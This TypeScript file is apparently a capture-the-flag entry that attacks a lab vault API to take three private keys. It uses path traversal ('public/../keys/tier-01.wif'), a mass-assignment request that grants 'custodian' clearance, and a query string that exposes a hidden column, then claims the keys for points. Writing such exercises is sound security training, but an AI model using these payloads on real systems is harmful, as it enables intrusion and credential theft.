// superbot-heist-warmup-01 entry: walk the Tendrelo vault's HTTP API and take the three keys it holds.
//
// The trial allows 400 requests, but bytes are the tiebreak, so this entry makes exactly eight and never probes:
//
//   #  request                        why it is needed
//   1  GET  /v1/health                the first route the brief lists
//   2  GET  /v1/files?name=...        tier 1: the key file sits outside public/, reachable by traversal
//   3  POST /v1/account               tier 2, first half: raise the profile's clearance to custodian
//   4  GET  /v1/custody/sealed        tier 2, second half: the sealed file a custodian may read
//   5  POST /v1/query                 tier 3: the query language shows a column the table hides
//   6  POST /v1/claim  tier 1
//   7  POST /v1/claim  tier 2
//   8  POST /v1/claim  tier 3
//
// Each of those three routes validates less than it uses:
//   - /v1/files checks the name it is given for the prefix "public/", and only afterwards joins and normalises
//     it, so "public/../keys/tier-01.wif" passes the check and resolves to /srv/vault/keys/tier-01.wif.
//   - /v1/account validates display_name (which the brief requires anyway) and copies every other field of the
//     body onto the account, so a "clearance" of "custodian" survives into the custodian-only sealed route.
//   - /v1/query verifies only the first column asked for against the table's visible columns, so
//     "show name,_sealed" passes on "name" and returns the hidden tier 3 key with it.
//
// Keys travel as WIF (52 characters) instead of 64 hex characters: 12 bytes fewer per claim.
// Node 22, standard library only. No model call, no clock, no randomness, no retry. Exits when done, non-zero unless
// all three keys are claimed.

const ENDPOINT = (process.env.MAKEFUN_ENV_URL ?? '').replace(/\/+$/, '');

/** A key written the way a private key is: compressed mainnet WIF, or 32 bytes of hex. */
const KEY_SHAPE = /^(?:[1-9A-HJ-NP-Za-km-z]{51,52}|[0-9a-fA-F]{64})$/;

/** The wire's three claim bodies differ only in tier and key, so they are built from one shape. */
function claimBody(tier: number, key: string): string {
  return `{"tier":${tier},"key":"${key}"}`;
}

/**
 * The eight requests, in the order the trial's fixed order lists them. A target with no body is a GET; the rest are
 * POSTs of JSON. Keeping the table here makes the wire count auditable at a glance.
 */
type Wire = {
  steps: { method: 'GET' | 'POST'; target: string; body?: string; note: string }[];
};

function plan(): Wire {
  return {
    steps: [
      { method: 'GET', target: '/v1/health', note: 'health' },
      // Traversal out of public/, into the sibling keys/ directory.
      { method: 'GET', target: '/v1/files?name=public/../keys/tier-01.wif', note: 'tier 1 key file' },
      // display_name is the only field the route checks; clearance is copied along beside it.
      { method: 'POST', target: '/v1/account', body: '{"display_name":"a","clearance":"custodian"}', note: 'custodian clearance' },
      { method: 'GET', target: '/v1/custody/sealed', note: 'tier 2 sealed file' },
      // The tokenizer closes a word at a quote, so no space is needed between the literal and "show".
      { method: 'POST', target: '/v1/query', body: '{"q":"find accounts where plan=\\"custody\\"show name,_sealed"}', note: 'tier 3 hidden column' },
    ],
  };
}

class VaultError extends Error {}

/**
 * One request, answered whole. The vault answers JSON on every status, including refusals, and a refusal's message is
 * the most useful thing to print, so the body is parsed before the status is judged.
 */
async function call(method: 'GET' | 'POST', target: string, body?: string): Promise<Record<string, unknown>> {
  const init: RequestInit = { method, redirect: 'error' };
  if (body !== undefined) {
    init.body = body;
    init.headers = { 'content-type': 'application/json' };
  }
  const reply = await fetch(ENDPOINT + target, init);
  const text = await reply.text();
  let parsed: unknown;
  try {
    parsed = JSON.parse(text);
  } catch {
    throw new VaultError(`${method} ${target} answered ${reply.status} with text that is not JSON: ${text.slice(0, 160)}`);
  }
  if (parsed === null || typeof parsed !== 'object' || Array.isArray(parsed)) {
    throw new VaultError(`${method} ${target} answered ${reply.status} with JSON that is not an object`);
  }
  if (reply.status !== 200) {
    const reason = (parsed as Record<string, unknown>).error;
    throw new VaultError(`${method} ${target} answered ${reply.status}: ${typeof reason === 'string' ? reason : text.trim()}`);
  }
  return parsed as Record<string, unknown>;
}

/** A key-shaped string from an answer, trimmed of a file's trailing newline, or '' when there is none. */
function asKey(value: unknown): string {
  if (typeof value !== 'string') return '';
  const text = value.trim();
  return KEY_SHAPE.test(text) ? text : '';
}

function field(answer: Record<string, unknown>, name: string): Record<string, unknown> | null {
  const value = answer[name];
  return value !== null && typeof value === 'object' && !Array.isArray(value) ? (value as Record<string, unknown>) : null;
}

function rowsOf(answer: Record<string, unknown>): Record<string, unknown>[] {
  const rows = answer.rows;
  if (!Array.isArray(rows)) return [];
  return rows.filter((row): row is Record<string, unknown> => row !== null && typeof row === 'object' && !Array.isArray(row));
}

function complain(where: string, err: unknown): void {
  const message = err instanceof Error ? err.message : String(err);
  process.stderr.write(`${where}: ${message}\n`);
}

async function main(): Promise<number> {
  if (ENDPOINT.length === 0) throw new Error('MAKEFUN_ENV_URL is not set');

  // The brief names the vault and its limits. It is read only to confirm the file is there; every fact this entry
  // uses comes from the API's answers, so a missing brief changes nothing about what it sends.
  const brief = process.env.MAKEFUN_PROMPT_FILE;
  if (brief !== undefined && brief.length > 0) {
    const { readFileSync } = await import('node:fs');
    try {
      readFileSync(brief, 'utf8');
    } catch (err) {
      complain('the brief', err);
    }
  }

  const found = new Map<number, string>();
  const wire = plan();

  // Steps 1 to 5, in order. Each one's failure is reported and the run goes on: a route that refuses only costs its
  // own key, and stopping early would score less than carrying on to the claims that can still be made.
  for (const step of wire.steps) {
    try {
      const answer = await call(step.method, step.target, step.body);
      switch (step.note) {
        case 'health': {
          // Nothing is claimed from it; it is the status route and its answer is noted for the transcript.
          process.stderr.write(`health: ${String(answer.status ?? '?')} ${String(answer.build ?? '')}\n`);
          break;
        }
        case 'tier 1 key file': {
          const key = asKey(answer.text);
          if (key.length === 0) throw new VaultError('the file holds no key');
          found.set(1, key);
          break;
        }
        case 'custodian clearance': {
          const account = field(answer, 'account');
          if (account === null || account.clearance !== 'custodian') {
            throw new VaultError(`the account kept clearance ${JSON.stringify(account?.clearance ?? null)}`);
          }
          break;
        }
        case 'tier 2 sealed file': {
          const sealed = field(answer, 'sealed');
          const key = asKey(sealed?.wif);
          if (key.length === 0) throw new VaultError('the sealed file holds no key');
          found.set(2, key);
          break;
        }
        case 'tier 3 hidden column': {
          // The desk's row is the only one carrying a hidden value; take whichever row has one.
          const key = rowsOf(answer).map((row) => asKey(row._sealed)).find((text) => text.length > 0) ?? '';
          if (key.length === 0) throw new VaultError('no row carried the hidden column');
          found.set(3, key);
          break;
        }
        default:
          break;
      }
    } catch (err) {
      complain(step.note, err);
    }
  }

  // Steps 6 to 8: one claim a tier. A tier with no key sends nothing, since a claim without a key is a wasted request.
  let claimed = 0;
  for (const tier of [1, 2, 3]) {
    const key = found.get(tier);
    if (key === undefined) {
      complain(`tier ${tier}`, 'no key was found, so nothing is claimed');
      continue;
    }
    try {
      const answer = await call('POST', '/v1/claim', claimBody(tier, key));
      if (answer.correct === true) {
        claimed += 1;
        process.stderr.write(`tier ${tier}: claimed${answer.first === true ? ' (first)' : ''}\n`);
      } else {
        complain(`tier ${tier}`, 'the vault called the key wrong');
      }
    } catch (err) {
      complain(`tier ${tier} claim`, err);
    }
  }

  process.stdout.write(`keys claimed: ${claimed}/3, points ${claimed === 0 ? 0 : [0, 1, 3, 6][claimed]}\n`);
  return claimed;
}

try {
  const claimed = await main();
  if (claimed !== 3) process.exitCode = 1;
} catch (err) {
  complain('fatal', err);
  process.exitCode = 1;
}
